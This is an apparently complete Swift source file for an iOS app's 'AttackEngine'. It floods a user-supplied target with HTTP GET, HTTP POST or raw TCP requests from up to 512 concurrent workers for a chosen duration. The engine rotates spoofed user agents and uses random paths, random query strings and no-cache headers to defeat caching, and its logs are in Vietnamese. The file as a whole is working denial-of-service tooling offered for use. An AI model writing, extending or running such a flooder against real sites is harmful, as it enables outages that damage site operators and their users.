import Foundation
import Combine
import Network
import UIKit

enum AttackMode: String, CaseIterable, Identifiable {
    case get
    case post
    case tcp
    case mixed

    var id: String { rawValue }

    var short: String {
        switch self {
        case .get:   return "GET"
        case .post:  return "POST"
        case .tcp:   return "TCP"
        case .mixed: return "MIX"
        }
    }

    var label: String {
        switch self {
        case .get:   return "HTTP GET"
        case .post:  return "HTTP POST"
        case .tcp:   return "TCP FLOOD"
        case .mixed: return "MIXED"
        }
    }
}

private final class OnceBox {
    private let lock = NSLock()
    private var fired = false

    func fire(_ block: () -> Void) {
        lock.lock()
        if fired {
            lock.unlock()
            return
        }
        fired = true
        lock.unlock()
        block()
    }
}

final class AttackEngine: ObservableObject {

    @Published var running = false
    @Published var requests: Int64 = 0
    @Published var errors: Int64 = 0
    @Published var bytes: Int64 = 0
    @Published var rps: Double = 0
    @Published var elapsed: Int = 0
    @Published var progress: Double = 0
    @Published var logs: [String] = []

    private let stateLock = NSLock()
    private var cReq: Int64 = 0
    private var cErr: Int64 = 0
    private var cBytes: Int64 = 0
    private var stopRequested = false

    private var startedAt: Date?
    private var endsAt: Date?
    private var ticker: Timer?
    private var session: URLSession
    private var lastReq: Int64 = 0
    private var lastTick: Date = Date()

    private static let userAgents: [String] = [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "curl/8.4.0",
        "python-requests/2.31.0"
    ]

    init() {
        session = AttackEngine.makeSession()
    }

    deinit {
        ticker?.invalidate()
    }

    private static func makeSession() -> URLSession {
        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 6
        cfg.timeoutIntervalForResource = 8
        cfg.httpMaximumConnectionsPerHost = 512
        cfg.requestCachePolicy = .reloadIgnoringLocalAndRemoteCacheData
        cfg.httpShouldUsePipelining = true
        cfg.allowsExpensiveNetworkAccess = true
        cfg.allowsConstrainedNetworkAccess = true
        cfg.waitsForConnectivity = false
        return URLSession(configuration: cfg)
    }

    // MARK: - Public API

    func start(rawTarget: String, seconds: Int, threads: Int, mode: AttackMode) {
        guard !running else { return }
        guard let parsed = ParsedTarget(rawTarget) else {
            pushLog("URL không hợp lệ")
            return
        }
        let duration = max(5, seconds)
        let threadCount = max(1, min(threads, 512))

        stateLock.lock()
        cReq = 0
        cErr = 0
        cBytes = 0
        stopRequested = false
        stateLock.unlock()

        requests = 0
        errors = 0
        bytes = 0
        rps = 0
        elapsed = 0
        progress = 0
        logs = []
        lastReq = 0
        lastTick = Date()

        session.invalidateAndCancel()
        session = AttackEngine.makeSession()

        let now = Date()
        startedAt = now
        endsAt = now.addingTimeInterval(Double(duration))
        running = true
        UIApplication.shared.isIdleTimerDisabled = true

        pushLog("target: \(parsed.display)")
        pushLog("mode \(mode.label) · threads \(threadCount) · \(duration)s")

        for i in 0..<threadCount {
            DispatchQueue.global(qos: .userInitiated).async { [weak self] in
                self?.workerLoop(index: i, target: parsed, mode: mode)
            }
        }
        startTicker()
    }

    func stop() {
        stateLock.lock()
        stopRequested = true
        stateLock.unlock()
        finish(reason: "ĐÃ DỪNG")
    }

    // MARK: - Workers

    private func shouldContinue() -> Bool {
        stateLock.lock()
        let stopped = stopRequested
        stateLock.unlock()
        if stopped { return false }
        if let end = endsAt, Date() >= end { return false }
        return true
    }

    private func workerLoop(index: Int, target: ParsedTarget, mode: AttackMode) {
        var counter = 0
        while shouldContinue() {
            counter += 1
            let useTCP: Bool
            switch mode {
            case .get, .post: useTCP = false
            case .tcp:        useTCP = true
            case .mixed:      useTCP = (counter % 3 == 0)
            }

            if useTCP {
                tcpHit(target: target, path: randomPath()) { [weak self] ok, sent in
                    self?.record(ok: ok, bytes: sent)
                }
            } else {
                let method = (mode == .post) ? "POST" : "GET"
                httpHit(target: target, method: method) { [weak self] ok, sent in
                    self?.record(ok: ok, bytes: sent)
                }
            }
        }
    }

    private func record(ok: Bool, bytes n: Int) {
        stateLock.lock()
        cReq += 1
        if !ok { cErr += 1 }
        cBytes += Int64(n)
        stateLock.unlock()
    }

    private func randomPath() -> String {
        let chars = "abcdefghijklmnopqrstuvwxyz0123456789"
        var s = "/"
        for _ in 0..<Int.random(in: 4...12) {
            s.append(chars.randomElement() ?? "x")
        }
        return s
    }

    // MARK: - HTTP

    private func httpHit(target: ParsedTarget, method: String, completion: @escaping (Bool, Int) -> Void) {
        var comps = URLComponents()
        comps.scheme = target.scheme
        comps.host = target.host
        comps.port = target.port
        comps.path = target.path
        comps.query = "r=\(Int.random(in: 100000...999999))"

        guard let url = comps.url else {
            completion(false, 0)
            return
        }

        var req = URLRequest(url: url)
        req.httpMethod = method
        req.setValue(AttackEngine.userAgents.randomElement() ?? "Mozilla/5.0", forHTTPHeaderField: "User-Agent")
        req.setValue("*/*", forHTTPHeaderField: "Accept")
        req.setValue("no-cache, no-store", forHTTPHeaderField: "Cache-Control")
        req.setValue("keep-alive, no-cache", forHTTPHeaderField: "Pragma")
        req.setValue(target.hitHost, forHTTPHeaderField: "Host")
        req.setValue("close", forHTTPHeaderField: "Connection")
        req.timeoutInterval = 6

        if method == "POST" {
            let body = String(repeating: "a", count: Int.random(in: 512...2048))
            req.httpBody = Data(body.utf8)
            req.setValue("application/x-www-form-urlencoded", forHTTPHeaderField: "Content-Type")
        }

        let sem = DispatchSemaphore(value: 0)
        var ok = false
        var received = 0

        let task = session.dataTask(with: req) { data, response, error in
            if error == nil, let http = response as? HTTPURLResponse {
                ok = true
                received = (data?.count ?? 0) + (http.statusCode > 0 ? 140 : 0)
            }
            sem.signal()
        }
        task.resume()

        if sem.wait(timeout: .now() + 7) == .timedOut {
            task.cancel()
            completion(false, 0)
        } else {
            completion(ok, received)
        }
    }

    // MARK: - Raw TCP

    private func tcpHit(target: ParsedTarget, path: String, completion: @escaping (Bool, Int) -> Void) {
        let host = target.host
        guard let port = NWEndpoint.Port(rawValue: target.tcpPort) else {
            completion(false, 0)
            return
        }

        let conn = NWConnection(host: NWEndpoint.Host(host), port: port, using: .tcp)
        let box = OnceBox()
        let ua = AttackEngine.userAgents.randomElement() ?? "Mozilla/5.0"
        let payload = "GET \(path) HTTP/1.1\r\nHost: \(target.hitHost)\r\nUser-Agent: \(ua)\r\nAccept: */*\r\nConnection: close\r\n\r\n"
        let data = Data(payload.utf8)

        conn.stateUpdateHandler = { state in
            switch state {
            case .ready:
                conn.send(content: data, completion: .contentProcessed({ error in
                    box.fire {
                        completion(error == nil, data.count)
                        conn.cancel()
                    }
                }))
            case .failed(_):
                box.fire {
                    completion(false, 0)
                    conn.cancel()
                }
            case .cancelled:
                box.fire {
                    completion(false, 0)
                }
            default:
                break
            }
        }

        conn.start(queue: DispatchQueue.global(qos: .userInitiated))

        DispatchQueue.global().asyncAfter(deadline: .now() + 5) {
            box.fire {
                completion(false, 0)
                conn.cancel()
            }
        }
    }

    // MARK: - Ticker / stats

    private func startTicker() {
        ticker?.invalidate()
        ticker = Timer.scheduledTimer(withTimeInterval: 0.25, repeats: true) { [weak self] _ in
            self?.tick()
        }
    }

    private func tick() {
        stateLock.lock()
        let r = cReq
        let e = cErr
        let b = cBytes
        stateLock.unlock()

        requests = r
        errors = e
        bytes = b

        let now = Date()
        let dt = now.timeIntervalSince(lastTick)
        if dt > 0 {
            rps = Double(r - lastReq) / dt
        }
        lastReq = r
        lastTick = now

        guard let s = startedAt, let end = endsAt else { return }
        let total = end.timeIntervalSince(s)
        let spent = now.timeIntervalSince(s)
        elapsed = Int(spent)
        progress = total > 0 ? min(1, max(0, spent / total)) : 0

        if running && now >= end {
            finish(reason: "HOÀN TẤT")
        }
    }

    private func finish(reason: String) {
        guard running else { return }
        running = false
        ticker?.invalidate()
        ticker = nil
        rps = 0
        UIApplication.shared.isIdleTimerDisabled = false

        stateLock.lock()
        let r = cReq
        let e = cErr
        let b = cBytes
        stateLock.unlock()

        requests = r
        errors = e
        bytes = b
        pushLog("\(reason) · \(r) req · \(e) err")
    }

    private func pushLog(_ text: String) {
        let f = DateFormatter()
        f.dateFormat = "HH:mm:ss"
        let line = "[\(f.string(from: Date()))] \(text)"
        DispatchQueue.main.async {
            self.logs.append(line)
            if self.logs.count > 60 {
                self.logs.removeFirst(self.logs.count - 60)
            }
        }
    }
}
